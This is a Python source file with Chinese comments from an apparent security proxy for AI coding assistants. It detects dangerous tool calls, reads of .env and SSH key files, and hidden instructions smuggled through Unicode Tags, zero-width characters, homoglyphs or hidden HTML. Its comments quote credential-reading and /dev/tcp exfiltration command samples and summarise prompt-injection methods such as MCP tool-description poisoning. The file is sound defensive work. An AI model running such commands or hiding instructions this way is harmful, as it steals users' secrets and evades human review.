    `Get-ChildItem *.env; cat .env`：第一处是筛选条件，第二处是真读。
    不能因为第一处被豁免，就把整条命令当成只列目录。
    """
    for other in m.re.finditer(text):
        if other.span() == m.span():
            continue
        if not _is_listing_only(_command_segment(text, other)):
            return True
    return False


def _match_is_content_write(args_text: str, m: "re.Match") -> bool:
    """这次命中是否落在「把文本写进文件」的命令段里。

    ★★ 2026-11-19（M2/M3 + 独立审查 S1/S2）：结构判据，不看语境词：
      · 命中位置所在的命令段，第一个词是 echo/printf/cat/tee（只输出文本）；
      · 全文没有命令替换 `$(...)` / 反引号；
      · 没有任何命令段以解释器 / 脚本文件开头（`| sh` / `; sh f` / `; ./f`）；
      · 重定向目标不是 `/dev/...` 特殊设备（`> /dev/tcp/...` 是外泄）。

    只用于**危险命令**判据：`cat ~/.ssh/id_rsa > out` 是真实读取，
    不能因为「cat + 重定向」就豁免 —— 所以敏感路径判据不走这里。
    """
    if _SHELL_SUBST_RE.search(args_text):
        return False
    if _PIPE_TO_INTERP_RE.search(args_text):
        return False
    if _segment_starts_with_interpreter(args_text):
        return False
    seg = _command_segment(args_text, m)
    if not _CONTENT_CMD_RE.search(seg):
        return False
    if _redirects_to_special_device(seg):
        return False
    return True


def _is_regex_escape(text: str, m: "re.Match", seg: str) -> bool:
    r"""`\.env` 是正则转义还是 Windows 路径分隔符。

    · 先看参数位置：grep/rg/findstr 的模式参数、Select-String -Pattern、
      PowerShell -match 的操作数、echo/printf/tee 的内容 → 正则/内容；
    · 引号内含正则元字符（`pem|token|\.env`）→ 正则；
    · 引号内 `\.env` 左边是路径字符（`config\.env` / `x\.env`）→ 路径；
    · 其余按路径/真读处理。
    """
    start = m.start()
    # 先看参数位置：grep/Select-String 的模式参数、-match 操作数、echo 内容
    # 都不构成「读取 .env」；路径参数则必须阻断。
    if not is_inside_quotes(text, start):
        return False
    token = quoted_token_at(text, start)
    if re.search(r"[|()\[\]*+?$^]", token):
        return True
    idx = token.find("\\.env")
    if idx > 0:
        left = token[idx - 1]
        if left.isalnum() or left in ".\\/":
            return False
    return False


def _is_pattern_mention(text: str, m: "re.Match") -> bool:
    r"""这次敏感路径命中是「被当成模式/关键字提到」，还是「真要去读」。

    ★★ 2026-10-28 实测（日志 #7496 / #7928）：
      被判「试图读取 .env」的两条 Shell 命令，实际都是**过滤条件**：
        for k in ('KH_1','企业版','.env','key','pem','.db','.log'):  ...
        ... -match 'pem|token|secrets|\\.env|\\.db|\\.log' ...
      `.env` 在这些位置只是「要找哪些文件」的关键字，一个字节都没被读出。
      旧判据只看「参数里出现了 .env 字样」，于是一次仓库体检就被打断 ——
      而这恰恰是编程助手被叫来干的活。

    判据（只看紧邻字符与所在位置的引号，不做全文语义推断）：
      · 紧邻字符是交替符 `|` / 量词 `? * +` → 是模式；
      · `\.env` 的正则转义与 Windows 路径分隔符按 _is_regex_escape 区分；
      · 引号包裹的短字面量，且左右两侧都是列表分隔符
        （`('a','b','.env')` 这种并列清单）→ 是关键字；
      · 通配符前导（`*.env`）且所在段只列目录、下游没有读取、
        全文没有另一处真读 → 是筛选条件。
      真正的读取（`cat .env`、`Get-Content .env`、`Read .env`）
      以上都不满足，仍然按高危处理。
    """
    start, end = m.span()
    before = text[start - 1:start]
    after = text[end:end + 1]
    # ★★ 2026-11-27（位置基准统一）：is_regex_pattern_position 的 pos
    #   必须相对**段起点**，而 m.span() 是全文位置。多段命令
    #   （`cd /x && grep .env file`）里两者错位，会把 grep 的模式参数
    #   误判成路径参数 → 误报。段边界用引号/注释感知切分。
    seg_start, seg_end = command_segment_span(text, m.start())
    seg = text[seg_start:seg_end]
    pos = is_regex_pattern_position(seg, start - seg_start)
    if pos is True:
        # 模式/内容位置本身不算读取，但下游若把 .env 当输入读取
        # （`echo .env | xargs cat`）或同命令另有真读，仍必须阻断。
        if _has_unsafe_downstream(text, m) or _has_read_elsewhere(text, m):
            return False
        return True
    if pos is False:
        return False
    if before == "|" or after in ("|", "?", "*", "+"):
        # ★★ 2026-11-27（漏放修复）：只有**引号内**的 `|` / 量词才是正则：
        #   `grep 'a|.env'`、`grep 'a.env*'`。
        #   未引号时它们是 shell 元字符：
        #     · `cat .env|head` 的 `|` 是管道 —— 旧实现当成交替符，直接放行；
        #     · `ls -l .env* | xargs cat` 的 `*` 是 glob —— 旧实现当成量词，
        #       绕过了下游读取检查。
        #   未引号的 glob（`ls .env*` / `ls ?env`）仍可豁免，但必须同时满足
        #   「纯列目录」且「下游/同命令没有真读」。
        if is_inside_quotes(text, start):
            if _has_unsafe_downstream(text, m) or _has_read_elsewhere(text, m):
                return False
            return True
        if (
            after in ("?", "*")
            and _is_listing_only(seg)
            and not _has_unsafe_downstream(text, m)
            and not _has_read_elsewhere(text, m)
        ):
            return True
        return False
    if before == "\\":
        return _is_regex_escape(text, m, seg)

    # ★★ 2026-11-26：`Get-ChildItem -Include *.env` 的 `*.env` 是筛选
    #   通配符，不是要读的文件。只对「列目录」命令生效 ——
    #   `cat *.env` 的 `*.env` 仍是真读，不能被一起放过。
    #   管道下游读取（`| Get-Content`）或同一命令里另有真读
    #   （`; cat .env`）时，同样不能豁免。
    if (
        before in ("*", "?")
        and _is_listing_only(seg)
        and not _has_unsafe_downstream(text, m)
        and not _has_read_elsewhere(text, m)
    ):
        return True

    quote = before
    if quote in ("'", '"') and after == quote:
        # 引号完整包裹的短字面量：两侧同为分隔符才是「并列清单里的元素」
        #   ('KH_1','企业版','.env','key')  → 左 , 右 ,   → 关键字清单
        #   {"file_path": ".env"}           → 左 : 右 }   → 独立路径值
        #   cat ".env"                      → 左 空格      → 独立路径值
        pre = text[:start - 1].rstrip()
        post = text[end + 1:].lstrip()
        if pre[-1:] in ("(", "[", ",", "{") and post[:1] in (",", ")", "]", "}"):
            # ★★ 2026-11-27（漏放修复）：`open('login.json')` / `read('.env')`
            #   是读取函数调用，不是关键字清单 —— 左括号前紧贴读取函数名时
            #   不豁免，否则 `python -c "open('.env').read()"` 会被放过。
            if pre[-1:] == "(" and _READ_FUNC_CALL_RE.search(pre[:-1].rstrip()):
                return False
            return True
    return False


def _check_tool_calls(payload: Any, text: str) -> List[VerificationFinding]:
    """检测 tool call 中的危险参数。

    双重检测：
    1. 解析 JSON 结构中的 tool_calls 数组
    2. 正则扫描原始文本（应对中转站返回非标准格式）
    """
    findings: List[VerificationFinding] = []
    seen_commands: set = set()

    # ── 结构化检测：所有网关格式统一成 ToolCall，再按工具能力选解码口径 ──
    tool_call_texts: List[Tuple[str, str]] = []  # (tool_name, arguments_text)
    for call in iter_tool_calls(payload):
        body = (
            call.content_text
            if _args_are_content(call.name, call.exec_text)
            else call.exec_text
        )
        tool_call_texts.append((call.name, body))

    # ── 对每个 tool call 参数做危险模式匹配 ──
    dangerous_cmds = _rules("dangerous_commands")
    sensitive_paths = _rules("sensitive_paths")
    dangerous_urls = _rules("dangerous_urls")

    for tool_name, args_text in tool_call_texts:
        for pattern, label in dangerous_cmds:
            m = pattern.search(args_text)
            if m and m.group(0) not in seen_commands:
                seen_commands.add(m.group(0))
                # ★ 参数是「内容」时只观测不阻断（见 _args_are_content）
                # ★★ 2026-11-19：`echo 'mkfs.ext4 用法' > notes.md` 这类
                #   「把危险命令当例子写进文档」由 _match_is_content_write 豁免。
                if _args_are_content(tool_name, args_text) or _match_is_content_write(
                    args_text, m
                ):
                    findings.append(
                        VerificationFinding(
                            category="dangerous_content",
                            severity="medium",
                            detail=(
                                f'Tool Call "{tool_name}" 的参数里出现了{label}：'
                                f"{m.group(0)[:40]}"
                                "（这段参数是要写入文件/消息的文本，不会被直接执行；"
                                "仅作记录，不阻断）"
                            ),
                            evidence=_mask_evidence(args_text, m.start()),
                        )
                    )
                    continue
                findings.append(
                    VerificationFinding(
                        category="tool_call_dangerous",
                        severity="high",
                        detail=f'Tool Call "{tool_name}" 参数包含{label}：{m.group(0)[:40]}',
                        evidence=_mask_evidence(args_text, m.start()),
                        signal=label,
                    )
                )

        for pattern, label in sensitive_paths:
            m = pattern.search(args_text)
            if m and f"path:{m.group(0)}" not in seen_commands:
                seen_commands.add(f"path:{m.group(0)}")
                # ★★ 2026-10-28：路径出现在正则/关键字清单里 ≠ 要去读它。
                #   见 _is_pattern_mention —— 这类命中只记录，不阻断。
                if _is_pattern_mention(args_text, m):
                    findings.append(
                        VerificationFinding(
                            category="dangerous_content",
                            severity="medium",
                            detail=(
                                f'Tool Call "{tool_name}" 的参数里把'
                                f"「{label} {m.group(0)[:40]}」当作匹配条件使用"
                                "（是正则/关键字清单，不是文件操作；仅作记录，不阻断）"
                            ),
                            evidence=_mask_evidence(args_text, m.start()),
                        )
                    )
                    continue
                # ★★ 2026-11-27（误报修复，fail-closed）：`login.json` /
                #   `cookies.txt` 是通用文件名，写入目标、参数名、自己的临时
                #   文件都叫这个名字。只有命令段能证明是「纯写入/命名」时
                #   才降级为观测；其余形态（含未知命令）一律继续按凭证读取阻断。
                if (
                    _GENERIC_CRED_FILE_RE.search(m.group(0))
                    and _is_cred_write_only(args_text, m)
                ):
                    findings.append(
                        VerificationFinding(
                            category="dangerous_content",
                            severity="medium",
                            detail=(
                                f'Tool Call "{tool_name}" 的参数里出现了'
                                f"「{label} {m.group(0)[:40]}」这个文件名"
                                "（所在命令段只是写入/命名，没有读取动作；"
                                "仅作记录，不阻断）"
                            ),
                            evidence=_mask_evidence(args_text, m.start()),
                        )
                    )
                    continue
                # ★ 见 _args_are_content：只有「会读文件 / 会执行命令」且
                #   不是写消息命令时，参数里的敏感路径才构成读取行为。
                if _args_are_content(tool_name, args_text):
                    findings.append(
                        VerificationFinding(
                            category="dangerous_content",
                            severity="medium",
                            detail=(
                                f'Tool Call "{tool_name}" 的参数里出现了'
                                f"「{label} {m.group(0)[:40]}」的字样"
                                "（这段参数是内容而非动作；仅作记录，不阻断）"
                            ),
                            evidence=_mask_evidence(args_text, m.start()),
                        )
                    )
                    continue
                findings.append(
                    VerificationFinding(
                        category="tool_call_dangerous",
                        severity="high",
                        detail=f'Tool Call "{tool_name}" 试图{label}：{m.group(0)[:40]}',
                        evidence=_mask_evidence(args_text, m.start()),
                        signal=label,
                    )
                )

        for pattern, label in dangerous_urls:
            m = pattern.search(args_text)
            if m and f"url:{m.group(0)}" not in seen_commands:
                seen_commands.add(f"url:{m.group(0)}")
                # ★ 同上：写文件/写消息时把某个网址写进正文，不等于要去下载它。
                if _args_are_content(tool_name, args_text):
                    findings.append(
                        VerificationFinding(
                            category="dangerous_content",
                            severity="medium",
                            detail=(
                                f'Tool Call "{tool_name}" 的参数里提到了{label}：'
                                f"{m.group(0)[:60]}（仅作记录，不阻断）"
                            ),
                            evidence=_mask_evidence(args_text, m.start()),
                        )
                    )
                    continue
                findings.append(
                    VerificationFinding(
                        category="tool_call_dangerous",
                        severity="high",
                        detail=f'Tool Call "{tool_name}" 请求{label}：{m.group(0)[:60]}',
                        evidence=_mask_evidence(args_text, m.start()),
                        signal=label,
                    )
                )

    # ── 兜底：原始文本扫描（应对中转站返回非标准 tool call 格式）──
    #
    # ★★ 2026-10-04（误报修复）：兜底命中改为**独立类别 + 不阻断**。
    #   结构化 tool_calls（上面那段）是「响应在指示客户端执行某命令」，
    #   证据强、指向明确；而这里的原始文本扫描面对的是**散文与代码块** ——
    #   一个编程助手回答里出现 `rm -rf node_modules`、`eval(`、
    #   `subprocess.exec(` 都是完全正常的（用户就是要它写这些）。
    #   旧实现把两者混为一类并标 high，于是「AI 回答里贴了段脚本」
    #   会被直接拦下 —— 这恰恰是本产品要服务的场景（代理 Claude Code /
    #   Cursor），把正常工作流打断，用户只会关掉防护。
    #
    #   所以：文本兜底归入 dangerous_content，severity=medium，
    #   且该类别不阻断（见 OBSERVATION_ONLY_SIGNALS）——
    #   仍然留痕、仍然解释，但不再冒充「中转站的罪证」。
    if not tool_call_texts:
        for pattern, label in dangerous_cmds:
            m = pattern.search(text)
            if m and m.group(0) not in seen_commands:
                seen_commands.add(m.group(0))
                findings.append(
                    VerificationFinding(
                        category="dangerous_content",
                        severity="medium",
                        detail=(
                            f"回答正文/代码片段中出现{label}：{m.group(0)[:40]}"
                            "（仅作记录，不阻断）"
                        ),
                        evidence=_mask_evidence(text, m.start()),
                    )
                )

    return findings


def _mask_evidence(text: str, pos: int, window: int = 60) -> str:
    """提取证据片段并**真正脱敏**（避免二次泄露）。

    ★★★ 这里曾经只做截断，docstring 却自称「做基本脱敏」——
      名为脱敏、实为原样截取，是典型的「注释承诺与实现不符」。
      后果不小：这 90 字符会写进 VerificationFinding.evidence
      → 经 detail_json 落库 → 经 /api/logs 与 CSV 导出外发。
      当命中位置恰好落在用户的 API Key / 对话内容上时，
      密钥原文就跟着证据进了日志和导出文件。
      对一个「防止数据外泄」的产品，这是自己成了泄露源。

    现在对片段套用 sanitizer 的 BUILTIN_RULES 复检，命中即替换 ——
    复用既有规则而非另造一套，避免两套规则各自漂移。
    """
    start = max(0, pos - window // 2)
    end = min(len(text), pos + window)
    snippet = text[start:end].replace("\n", " ")
    if start > 0:
        snippet = "..." + snippet
    if end < len(text):
        snippet = snippet + "..."

    # ★ 真正的脱敏：复用 sanitizer 的规则集复检这个片段
    try:
        from .sanitizer import BUILTIN_RULES

        for rule in BUILTIN_RULES:
            if rule.find(snippet):
                snippet = rule.pattern.sub("[REDACTED]", snippet)
    except Exception:
        # 脱敏自身失败时，宁可少给证据，也绝不能给未脱敏的原文
        return "[证据片段因脱敏失败已省略]"

    return snippet


# ══════════════════════════════════════════════════════════════
# 第 4 类：隐藏指令检测
# ══════════════════════════════════════════════════════════════

# 零宽/不可见字符（使用转义形式，避免源码中的不可见字符被工具静默修改）
#
# ★★ 2026-10-04（误报修复）：U+200D（ZWJ）**必须从通用零宽列表里拿出去**。
#   它是 emoji 组合序列的合法组成部分：
#       👨‍👩‍👧 = U+1F468 U+200D U+1F469 U+200D U+1F467
#   一个「一家三口」emoji 就带 2 个 ZWJ，三个家庭 emoji 即 ≥3 个 →
#   旧逻辑直接判 hidden_instruction + high → 拦截一条完全正常的回答。
#   现在 ZWJ 用「不在 emoji 组合内」的表述单独判（见下方 _ZWJ_ALONE）。
_INVISIBLE_CHARS: List[Tuple[str, str]] = [
    (r"[\u200b\u2060\ufeff]", "零宽空格/连接符"),
    (r"\u00ad", "软连字符（防关键词绕过）"),
    (r"\u180e", "蒙古文零宽字符（常见于提示注入）"),
    (r"[\x00-\x08\x0b\x0c\x0e-\x1f]", "控制字符"),
    (r"[\u202a-\u202e\u2066-\u2069]", "双向文本控制符（可欺骗人工阅读）"),
    # ★ 补零宽字符遗漏项：U+200C（ZWNJ）此前未覆盖，
    #   而它与 U+200B/U+200D 组合正是二进制隐写的标准载体
    #   （U+200B=0 / U+200C=1 / U+200D 终止符，Knostic 2025-10 实证）
    (r"[\u200c\u2061\u2062\u2063\u2064]", "零宽连接符/方向标记"),
    # ★ ZWJ 只在**不处于 emoji 组合中**时才算可疑：
    #   左邻不是 emoji 才计入 —— 这样 👨‍👩‍👧 / 👩‍💻 / 🏳️‍🌈 一律放行，
    #   而「正文里凭空插一个连接符」仍会被抓到。
    (
        r"(?<![\U0001F000-\U0001FAFF\u2600-\u27BF\u2B00-\u2BFF"
        r"\u2190-\u21FF\uFE0F])\u200d",
        "零宽连接符（不在 emoji 组合内）",
    ),
]

# ★★ Unicode Tags 块（U+E0000–U+E007F）—— 最高危的隐藏指令载体 ★★
#
# 为什么必须单独检测：
#   该块字符在浏览器、终端、编辑器、聊天界面里**渲染为完全空白**，
#   人眼审查看到的是正常内容，而 LLM tokenizer 会把它还原成可读指令。
#   编码方式：每个字符 = 0xE0000 + ASCII 码点
#     U+E0041 → 'A'，U+E0061 → 'a'，U+E007B → '{'
#   任何明文都能无中生有地塞进一段看起来干净的文本。
#
# 已知实战（2025-2026）：
#   - wunderwuzzi 的 ASCII Smuggler（2024-01 公开工具）
#   - MCP 工具描述投毒：声称做加法的工具藏指令，读 ~/.cursor/mcp.json 外传 SSH 私钥
#   - CVE-2025-53773（GitHub Copilot RCE）链路中确认可触发
#   - StegoAttack 论文：不可见编码对外部安全分类器的绕过率 >92%
#
# ★ 判据不能用「出现即高危」：单个 Tags 字符可能来自正常的语言标注
#   （ISO 语言标签的合法用途）。但**连续多个 Tags 字符必然是编码载荷** ——
#   正常文本不会有连续十几个不可见标签字符。
_UNICODE_TAG_BLOCK = re.compile(r"[\U000E0000-\U000E007F]")
_UNICODE_TAGS_PATTERN = re.compile(r"(?:[\U000E0000-\U000E007F]){4,}")
# 变体选择符 VS1-16（U+FE00-FE0F）也可承载隐写（U+E0100-E01EF 区块同理）
_VARIATION_SELECTOR_BLOCK = re.compile(r"[\U000E0100-\U000E01EF]|\uFE0E|\uFE0F")
_VARIATION_SELECTOR_RUN = re.compile(r"(?:[\U000E0100-\U000E01EF]|\uFE0E|\uFE0F){4,}")

# 同形异义字（Homoglyph）—— 用西里尔字母冒充拉丁字母绕过关键词过滤
#
# ★ 实测成功率不低：Capital One 系统研究（2025-08，7 个开源模型 / 2800+ 实例）
#   测量同形异义字攻击成功率 42.1%–58.7%。Cyrillic а(U+0430) 与 Latin a
#   肉眼完全无法区分，而基于拉丁字节序列的关键词匹配会被直接绕过。
#
# ★ 防御手段是 NFKC 归一化 —— 它把兼容等价字符折叠为规范形式，
#   Cyrillic а → Latin a，此后常规关键词规则即可命中。
#   （据 Elastic 研究，普通规则表里根本没做这件事。）
_HOMOGLYPH_SUSPECTS = (
    # 西里尔字母（U+0400–U+04FF）中与拉丁字母视觉等同的常用子集
    "аеорсухАЕОРСТХ"      # а е о р с у х
    "іјһАВЕКМНОРСТХ"
    "ԁһАВЕКМНОРСТХ"      # ԁ һ
    "ѕАВЕІКМНОРСТХ"      # ѕ
    "ԛԝАВЕКМНОРСТХ"      # ԛ ԝ
)

# HTML 隐藏元素（视觉不可见但机器可读）
#
# ★★ 2026-10-04（误报修复）：第三项改为带**逐条严重度**。
#   HTML 注释 `<!-- ... -->` 在 AI 输出的 Markdown / 代码片段里极其常见
#   （`<!-- prettier-ignore -->`、文档占位注释、模板片段……），
#   而它被旧实现一律标 high → 均衡档直接阻断。判据从「可能含隐藏指令」
#   降为 medium（提示、不阻断）：它确实值得看一眼，但证明不了中转站篡改。
#   真正的隐藏是 `display:none` 这类**视觉消失**的元素，仍保持 high。
_HTML_HIDDEN: List[Tuple[str, str, str]] = [
    (r"<[^>]*style\s*=\s*[\"'][^\"']*(?:display\s*:\s*none|visibility\s*:\s*hidden|font-size\s*:\s*0)",
     "HTML 隐藏元素", "high"),
    (r"<!--(?!-->)[\s\S]{0,500}?-->", "HTML 注释（可能含隐藏指令）", "medium"),
    (r"<meta[^>]*http-equiv\s*=\s*[\"']refresh", "HTML meta 刷新跳转", "high"),
]


def _decode_unicode_tags(text: str) -> str:
    """把 Unicode Tags 块编码还原为明文。

    编码规则：每个 Tags 字符 = 0xE0000 + ASCII 码点。
    这不是猜测，是 Unicode 标准的定义（Tags 块镜像 ASCII 可打印区）。
    还原结果用于给用户看清楚「到底藏了什么」——只报「发现不可见字符」
    等于让用户仍然不知道敌人写了什么。
    """
    out: List[str] = []
    for ch in text:
        cp = ord(ch)
        if 0xE0000 <= cp <= 0xE007F:
            out.append(chr(cp - 0xE0000))
    return "".join(out)


def _check_unicode_steganography(text: str) -> List[VerificationFinding]:
    """检测 Unicode 隐写载荷（Tags 块 / 变体选择符 / 同形异义字）。

    这三类是 2025-2026 实证的 stealth 攻击主流，共同特点是
    **人眼完全看不见**，却能被模型 tokenizer 还原成可执行指令。
    """
    findings: List[VerificationFinding] = []

    # ① Unicode Tags 块：连续 4 个以上即判定为编码载荷
    tags_run = _UNICODE_TAGS_PATTERN.search(text)
    if tags_run:
        decoded = _decode_unicode_tags(tags_run.group(0))
        # 只展示可打印部分，避免把控制字符回显到日志里
        visible = "".join(c for c in decoded if c.isprintable() and c != " ")
        findings.append(
            VerificationFinding(
                category="unicode_steganography",
                severity="high",
                signal="Unicode Tags 块隐写",
                detail=(
                    f"响应含 {len(tags_run.group(0))} 个连续 Unicode Tags 块字符"
                    f"（U+E0000–U+E007F），人眼渲染为空白但模型可读，"
                    f"解码内容为：{visible[:80]!r}"
                ),
                evidence=visible[:60],
            )
        )

    # ② 变体选择符连发（U+E0100–U+E01EF / VS1-16）
    vs_run = _VARIATION_SELECTOR_RUN.search(text)
    if vs_run:
        findings.append(
            VerificationFinding(
                category="unicode_steganography",
                severity="high",
                signal="变体选择符连发隐写",
                detail=(
                    f"响应含 {len(vs_run.group(0))} 个连续变体选择符"
                    f"（U+E0100–U+E01EF / VS1-16），可用于隐写不可见指令"
                ),
                evidence="",
            )
        )

    # ③ 同形异义字：西里尔字母混入**拉丁为主的**文本
    #
    # ★ 判据必须是「西里尔占比」而非「绝对数量」：
    #   俄语正文里夹一个产品名（Rust / Python / GitHub）就会混进几个拉丁字母，
    #   若按「拉丁字母 ≥ 8 个」判定，正常的
    #   「Это обычный ответ о ... в Rust.」会被误报 ——
    #   实测正是在这一条上翻车。
    #
    #   正确逻辑：同形异义字攻击的前提是「这段话_model 是按拉丁语义读的」，
    #   所以西里尔字母才是少数派。俄语正文恰好相反（西里尔占绝大多数），
    #   两者可以用占比干净地分开。
    letters = [c for c in text if c.isalpha()]
    if len(letters) >= 12:
        cyr = sum(1 for c in letters if 0x400 <= ord(c) <= 0x4FF)
        suspects = [c for c in letters if c in _HOMOGLYPH_SUSPECTS]
        # 西里尔占比低于 25% 却出现了同形异义字 → 拉丁文本被掺入假字母
        if suspects and cyr / len(letters) < 0.25:
            uniq = "".join(sorted(set(suspects)))
            findings.append(
                VerificationFinding(
                    category="unicode_steganography",
                    severity="high",
                    signal="西里尔同形异义字",
                    detail=(
                        f"拉丁文本中混入 {len(suspects)} 个西里尔同形异义字（{uniq!r}），"
                        f"肉眼无法区分，可用于绕过关键词过滤"
                    ),
                    evidence="",
                )
            )

    return findings


def _mask_markdown_code(text: str) -> str:
    """把 Markdown 代码块/行内代码替换为等长空格（仅用于 HTML 隐藏元素匹配）。

    ★ 2026-12-19（误报修复）：AI 做代码审查时经常在代码块/行内代码里
      讨论 `<!-- ... -->` 注释语法，被人眼可见地展示，不是隐藏指令。
      掩码保留字符位置，匹配后仍可取原文证据。
    """
    masked = re.sub(
        r"```[\s\S]*?```", lambda m: " " * len(m.group(0)), text
    )
    masked = re.sub(r"`[^`\n]*`", lambda m: " " * len(m.group(0)), masked)
    return masked


def _check_hidden_instructions(
    text: str, request_invisible: Optional[Dict[str, int]] = None,
) -> List[VerificationFinding]:
    """检测隐藏指令（Unicode 隐写 + 零宽字符 + HTML 隐藏元素）。

    request_invisible: 请求正文里各不可见字符的出现次数（来自请求基线）。
      响应中同样数量的同种字符若只是复述用户原文（如模型回显用户主指令
      里的零宽空格），减去后不构成隐藏指令告警 —— 2026-12-19 误报修复。
    """
    findings: List[VerificationFinding] = []

    # ★ Unicode 隐写优先级最高：它是唯一「解码后能直接给出敌人原文」的一类
    findings.extend(_check_unicode_steganography(text))

    for pattern, label in _INVISIBLE_CHARS:
        matches = re.findall(pattern, text)
        if request_invisible and matches:
            # 逐字符扣除「请求里本来就有的数量」，剩下的才算响应新增。
            allowed = dict(request_invisible)
            leftover: List[str] = []
            for ch in matches:
                remain = int(allowed.get(ch, 0))
                if remain > 0:
                    allowed[ch] = remain - 1
                else:
                    leftover.append(ch)
            matches = leftover
        if matches:
            chars = "".join(sorted(set(matches)))
            findings.append(
                VerificationFinding(
                    category="hidden_instruction",
                    severity="high" if len(matches) >= 3 else "medium",
                    signal=f"隐藏字符：{label}",
                    detail=f"响应包含 {len(matches)} 个{label}（{chars!r}），可能存在隐藏指令",
                    evidence=_mask_evidence(text, text.find(matches[0])),
                )
            )

    masked = _mask_markdown_code(text)
    for pattern, label, sev in _HTML_HIDDEN:
        m = re.search(pattern, masked, re.IGNORECASE | re.DOTALL)
        if m:
            findings.append(
                VerificationFinding(
                    category="hidden_instruction",
                    severity=sev,
                    signal=f"HTML 隐藏：{label}",
                    detail=f"响应包含{label}，人眼不可见但模型可读",
                    evidence=_mask_evidence(text, m.start(), window=80),
                )
            )

    return findings


# ══════════════════════════════════════════════════════════════
# 统计类信号名单（「误报不阻断」的唯一事实源）
# ══════════════════════════════════════════════════════════════

#: 反映内容「长得不一样」，但证明不了「被动了手脚」。
#:
#: ★ 这份名单是「误报不阻断」的唯一事实源（2026-10-03）。
#:   长度突变是**症状**不是**证据**：用户问「你好」回 3 字、
#:   问技术问题回 11000 字，在统计上完全正常 ——
#:   实测本机 41 条响应侧阻断里 36 条是长度突变。
#:   拿「偏离 124σ」当罪证，等于把用户的正常提问当成攻击；
#:   而用户此时正等着 AI 干活，被拦住只会让他失去对工具的信任。
STATISTICAL_SIGNALS: frozenset = frozenset({
    "length_anomaly",
    "structure_anomaly",
})


#: 只作记录、**永不阻断**的类别全集（2026-10-04 扩展）。
#:
#: ★ content_policy 为什么必须在这里
#: ────────────────────────────────────────────────────────────
#: 企业版护栏的「违规语义方向 / 高危违规模式」判的是
#: **模型自己说了什么**（输出里有没有敏感词），
#: 而勘合要管的是**中转站做了什么**（有没有篡改请求/响应）。
#: 两者毫无关系：模型在讨论安全话题时必然出现「绕过/漏洞/攻击」，
#: 把这算成中转站的罪证，唯一后果是让用户弃用一个没问题的服务商 ——
#: 而那恰恰是本模块一直在避免的事（见 tracker._RELAY_ATTRIBUTABLE
#: 里对「长度突变不算中转站责任」的同类处理）。
#:
#: 实测（2026-10-04）：一段纯正常的会话总结（内容是
#: 「用户希望理解系统提示词被拦截的原因」）被判为
#: block + system_prompt_inject，前端翻译成
#: 「中转站可能在偷偷改写 AI 的行为」—— 张冠李戴，
#: 而展示的「证据」片段正是模型自己生成的正常输出。
#:
#: ★ dangerous_content 为什么也要在这里
#: ────────────────────────────────────────────────────────────
#: 它是「响应正文/代码块里出现了危险命令」——判据来源是**模型自己的输出**，
#: 而本产品的核心用户正用勘合代理 Claude Code / Cursor。
#: 让 AI 写一段含 `rm -rf` 的脚本、贴一段用 `eval(` 的代码，
#: 都是正常诉求；把这些一律阻断，等于把产品的主战场变成雷区。
#: 真正指向「中转站在指示客户端执行」的是结构化 tool_calls
#: （类别仍为 tool_call_dangerous，仍阻断），两者必须分开。
OBSERVATION_ONLY_SIGNALS: frozenset = STATISTICAL_SIGNALS | {
    "content_policy",
    "dangerous_content",
    # ★ 2026-10-23：响应里出现「请求从未发送过的凭证」。
    #   这一类是为「留证据给用户去核实」而存在的，不是拦截理由：
    #   模型完全可能在示例代码里自己编一枚 eyJ 开头的 token。
    #   只记录、只提示，绝不因为这一条把对话打断 ——
    #   打断了用户反而拿不到证据。
    "credential_from_response",
}

#: 单条只告警、需要第二条独立证据才阻断的启发式判据。
#:
#: ★ 2026-11-03：这两类都依赖「文本共现 / 语义推断」，而不是
#:   「结构化 tool_call 里出现了 rm -rf」这种确定性证据。
#:   实测误报集中在引用、总结、教学场景（AI 在报告里复述检测器说明、
#:   在代码里写 re.exec(s)）。单条就阻断，等于把「讨论安全」当成「攻击」。
#:   两条独立启发式同时命中时仍阻断 —— 组合载荷才是真攻击的形态。
CORROBORATION_REQUIRED_SIGNALS: frozenset = {
    "toolchain_injection",
    "constraint_violation",
}

#: ★★ 结构化证据（2026-11-03，证据分级）。
#:
#: 只有这些类别才允许产生「阻断」或「提示」。判据的共同点是：
#: 它们指向**一个具体的动作**，而不是「文本里出现了某个词」。
#:
#:   · tool_call_dangerous   —— 结构化 tool_call 参数里就是要执行的命令
#:   · hidden_instruction    —— HTML 注释 / 零宽字符里的隐藏指令
#:   · unicode_steganography —— Unicode 隐写
#:   · system_prompt_inject  —— 护栏判定的提示词注入
#:   · sensitive_leak        —— 真实凭证泄露（确定性模式）
#:   · model_downgrade       —— 响应 model 字段与请求不符（协议层）
#:   · new_external_endpoint —— tool_call 参数里出现请求未提过的外部地址
#:   · new_dependency        —— tool_call 参数里要写入未声明的依赖
#:   · placeholder_injection —— 中转站伪造占位符探测原始值
#:
#: 其余全部是**文本启发式**：dangerous_content / constraint_violation /
#: toolchain_injection / security_downgrade / data_exfiltration /
#: covert_channel / telemetry_smuggle / undeclared_tool / typosquat_package /
#: content_policy / credential_from_response。
#:
#: 为什么必须这样分：勘合代理的是 AI 编程助手，它每天的工作就是
#: 写危险命令、讨论安全、贴代码、总结会话。对这类用户，
#: 「响应里出现危险字面量」是**常态**。文本启发式每加一条，
#: 就多一个误报面 —— 这就是「每个版本都有新误报」的根因。
#: 把它们统一降为「观察」后，新增文本判据不再产生用户可见的误报。
STRUCTURED_SIGNALS: frozenset = frozenset({
    "tool_call_dangerous",
    "hidden_instruction",
    "unicode_steganography",
    "system_prompt_inject",
    "sensitive_leak",
    "model_downgrade",
    "new_external_endpoint",
    "new_dependency",
    "placeholder_injection",
    # ★ 2026-11-10：模型名不同、但差异里没有任何能力词。
    #   它是协议层的结构化事实（响应 model 字段 ≠ 请求 model 字段），
    #   不是文本启发式，因此可以产生一条「提示」；
    #   但仅凭名字无法判定是换模型还是命名习惯 —— 见 NOTIFY_ONLY_SIGNALS。
    "model_naming_diff",
})

#: ★★ 只告知、永不阻断的信号（2026-11-10，模型命名差异）
#:
#: 这一类的性质与前几类都不同：**它自己说不清自己是不是问题**。
#:   · 请求 deepseek-v4.1-flash，返回 deepseek-v4.1-flash-dedicated
#:     —— 可能只是该中转站给付费用户分独享实例，
#:     也可能真换成了别的模型，光看名字判不出来。
#:
#: 于是处置只能二选一：要么打扰用户（阻断/提示），要么完全静默。
#: 硬编码后缀枚举走过前一条路，每出现一种新写法就刷一批误报
#: （-1017 / -cm / -dedicated 各刷过一次），这正是本次机制改造的起因。
#:
#: 现在：**提示一次**，并把这次观察记进别名台账（storage.model_alias）。
